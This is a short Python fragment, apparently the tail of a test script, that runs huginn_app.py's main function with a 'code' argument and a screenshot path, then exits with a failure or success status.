sys.argv = ["huginn_app.py", "code", str(w), "--shot", str(Path(home) / "unused.png")]
try:
    ha.main()
except SystemExit:
    pass
sys.exit(1 if failed or not passed else 0)
